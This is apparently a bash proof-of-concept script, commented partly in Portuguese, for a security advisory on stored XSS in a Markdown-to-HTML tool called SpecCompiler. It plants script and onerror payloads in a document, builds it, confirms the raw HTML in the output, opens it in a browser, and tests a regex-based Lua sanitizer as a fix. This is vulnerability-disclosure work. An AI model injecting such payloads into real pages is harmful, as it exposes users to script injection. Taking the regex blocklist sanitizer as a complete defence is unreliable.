#!/usr/bin/env bash
# =============================================================================
# SpecCompiler — PoC: stored XSS via raw HTML/JS passthrough
# CWE-79 (advisory: 08-stored-xss-raw-html-passthrough)
#
# Raw HTML in the Markdown is passed through and bundled unescaped into the
# generated web app. NOTE: the payload must be a *block-level* HTML element
# (<script>, <div>…</div>, <iframe>); a bare inline <img>/<svg> is escaped by
# the reader. Use ONLY in an authorized lab.
#
#   SPECCOMPILER_HOME=/path/SpecCompiler VENDOR=$HOME/specc-vendor bash poc.sh
# =============================================================================
set -euo pipefail

: "${SPECCOMPILER_HOME:?export SPECCOMPILER_HOME=<checkout do commit vulnerável>}"
VENDOR="${VENDOR:-$HOME/specc-vendor}"
WORK="${WORK:-$HOME/xss-rawhtml-poc}"
LUA="${LUA:-lua5.4}"                      # usado só no passo 5 (opcional)
MARKER="${MARKER:-Poc-San-Script}"        # marcador do alert exibido no print do script

export SPECCOMPILER_DIST="$VENDOR"
export LUA_PATH="$SPECCOMPILER_HOME/src/?.lua;$SPECCOMPILER_HOME/src/?/init.lua;$SPECCOMPILER_HOME/?.lua;$SPECCOMPILER_HOME/?/init.lua;$VENDOR/?.lua;$VENDOR/?/init.lua;$VENDOR/slaxml/?.lua;;"
export LUA_CPATH="$VENDOR/?.so;$VENDOR/?/?.so;;"

hr(){ printf '\n\033[1;36m== %s ==\033[0m\n' "$1"; }

hr "0. Revisão"
git -C "$SPECCOMPILER_HOME" rev-parse HEAD

hr "1. Projeto com HTML cru (payload em BLOCO)"
rm -rf "$WORK"; mkdir -p "$WORK/proj"; cd "$WORK/proj"
cat > project.yaml <<'YAML'
project:
  code: XSS
  name: stored XSS PoC (raw HTML)
template: default
output_dir: build/
doc_files: [doc.md]
outputs:
  - format: html5
    path: www/{spec_id}.html
html5:
  standalone: true
YAML
cat > doc.md <<MD
# Stored XSS via raw HTML passthrough

Texto normal.

<script>alert('$MARKER')</script>

<div><img src=x onerror=alert('$MARKER')></div>
MD
cat doc.md
echo "NOTE: <img>/<svg> inline é escapado; aqui usamos blocos (<script>, <div>)."

hr "2. Build"
pandoc --from markdown --to json \
  --lua-filter "$SPECCOMPILER_HOME/src/filter.lua" \
  --metadata-file project.yaml project.yaml -o /dev/null || true
echo "--- log acima deve citar: Generated html5: build/www/doc.html ---"

hr "3. Evidência — HTML cru no output"
if grep -nE "<script>alert|<div><img" build/www/doc.html; then
  echo ">>> XSS CONFIRMADO: HTML cru no build/www/doc.html"
else
  echo ">>> payload não encontrado em doc.html"
fi
echo "index.html (app bundlado) contém o payload: $(grep -cE "<script>alert|<div><img" build/www/index.html 2>/dev/null || echo 0)"

hr "4. Abrir no navegador (para o print da execução)"
URL="file://$WORK/proj/build/www/index.html"
echo "URL: $URL"
opened=0
if [ "${NO_OPEN:-0}" = "1" ]; then
  echo "(NO_OPEN=1 — não abrindo automaticamente; abra a URL acima manualmente)"
else
  for b in firefox chromium google-chrome xdg-open; do
    if command -v "$b" >/dev/null 2>&1; then
      echo "abrindo com: $b"
      "$b" "$URL" >/dev/null 2>&1 &
      opened=1; break
    fi
  done
  [ "$opened" = 1 ] || echo "(nenhum navegador encontrado — abra a URL acima manualmente)"
fi

hr "5. Validação da correção (sanitizar o corpo antes de empacotar)"
if [ "${SKIP_FIX:-0}" = "1" ]; then
  echo "[skip] SKIP_FIX=1 — pulando a validação da correção."
elif ! command -v "$LUA" >/dev/null 2>&1; then
  echo "[skip] '$LUA' não encontrado — instale (apt install lua5.4) ou defina \$LUA=... ."
  echo "       Passo opcional; a reprodução (passos 1–3) não depende dele."
else
"$LUA" - <<'LUA'
-- Sanitização allow-list do corpo antes de embutir em index.html.
local function sanitize(body)
  body = body:gsub("<script[^>]*>.-</script%s*>", "")
  body = body:gsub("<iframe[^>]*>.-</iframe%s*>", "")
  body = body:gsub("%son%w+%s*=%s*\"[^\"]*\"", "")
  body = body:gsub("%son%w+%s*=%s*'[^']*'", "")
  body = body:gsub("%son%w+%s*=%s*[^%s>]+", "")
  return body
end
local p = [[<script>alert(1)</script><div><img src=x onerror=alert(2)></div>]]
local s = sanitize(p)
print("in : "..p)
print("out: "..s)
print((s:find("<script") == nil and s:find("onerror") == nil) and "[PASS] corpo sanitizado" or "[FAIL] ainda injetavel")
LUA
fi

hr "Done"
echo "Evidência: $WORK/proj/build/www/doc.html  e  $WORK/proj/build/www/index.html"
echo "Cleanup:   rm -rf '$WORK'"
